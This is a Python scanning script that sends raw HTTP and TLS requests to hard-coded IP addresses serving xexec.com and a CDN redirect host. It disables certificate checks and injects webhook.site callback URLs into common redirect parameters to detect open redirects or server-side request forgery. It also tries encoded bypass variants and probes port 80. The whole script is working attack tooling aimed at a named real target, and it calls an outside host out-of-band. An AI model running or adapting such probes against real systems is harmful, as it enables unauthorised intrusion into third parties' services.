import socket, ssl, time

IP = '52.48.213.89'
IPS = ['54.73.131.134', '54.220.210.235', '52.48.213.89']
RX = 'xexec-redirects.production.core.rg-cdn.net'
T = '19bab47f-4fc5-409f-bbe9-d12e2e594958'
WH = 'webhook.site/' + T

def raw(ip, sni, reqline, hosthdr, t=5.0, mx=1500, port=443, hdrs=''):
    try:
        s = socket.create_connection((ip, port), timeout=t); s.settimeout(t)
        if port == 443:
            cs = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); cs.check_hostname = False; cs.verify_mode = ssl.CERT_NONE
            s = cs.wrap_socket(s, server_hostname=sni)
        s.sendall(('%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n%sConnection: close\r\n\r\n' % (reqline, hosthdr, hdrs)).encode('latin1'))
        d = b''
        while len(d) < mx:
            try: x = s.recv(4096)
            except Exception: break
            if not x: break
            d += x
        s.close()
        head, _, body = d.partition(b'\r\n\r\n')
        return head.decode('latin1', 'replace'), body
    except Exception as e:
        return 'ERR %s' % type(e).__name__, b''

def first(h):
    return h.split('\r\n')[0] if h else ''
def loc(h):
    for l in h.split('\r\n'):
        if l.lower().startswith('location:'): return l.split(':', 1)[1].strip()
    return ''

print('== OOB2 fresh token', T)
k = 0
for host in [RX, 'xexec.com']:
    for pn in ['url', 'target', 'redirect', 'next', 'returnUrl', 'u', 'dest', 'path', 'to', 'link']:
        k += 1
        q = '/?%s=//%s?t=z%d' % (pn, WH, k)
        h, b = raw(IP, host, 'GET ' + q, host)
        print('O', host[:11], pn[:9], '=>', first(h)[:24], 'len=%d' % len(b))
print('== OOB2 encoded-ish')
for q in ['/?url=//webhook.site/' + T + '?t=z20', '/?url=ht' + '%74' + 'p:' + '%2f' + '%2f' + 'webhook.site/' + T + '?t=z21',
          '/?url=https' + ':' + '%2f' + '%2f' + 'webhook.site/' + T + '?t=z22', '/?url=//webhook.site/' + T + ':443/?t=z23',
          '/?url=ws://webhook.site/' + T + '?t=z24', '/?url=\\webhook.site/' + T + '?t=z25']:
    h, b = raw(IP, RX, 'GET ' + q, RX)
    print('OE', q[:60], '=>', first(h)[:24])
print('== PORT 80')
for ip in IPS:
    for host in ['xexec.com', RX]:
        h, b = raw(ip, host, 'GET /', host, port=80)
        print('P80', ip, host[:11], '=>', first(h)[:30], 'LOC=', loc(h)[:60], 'len=%d' % len(b))
print('== PORT 80 weird')
h, b = raw(IP, 'xexec.com', 'GET /foo', 'xexec.com', port=80)
print('P80b', first(h)[:30], loc(h)[:70])
h, b = raw(IP, RX, 'GET /', RX, port=80, hdrs='X-Forwarded-Proto: https\r\n')
print('P80c', first(h)[:30], 'len=%d' % len(b))
print('DONE')
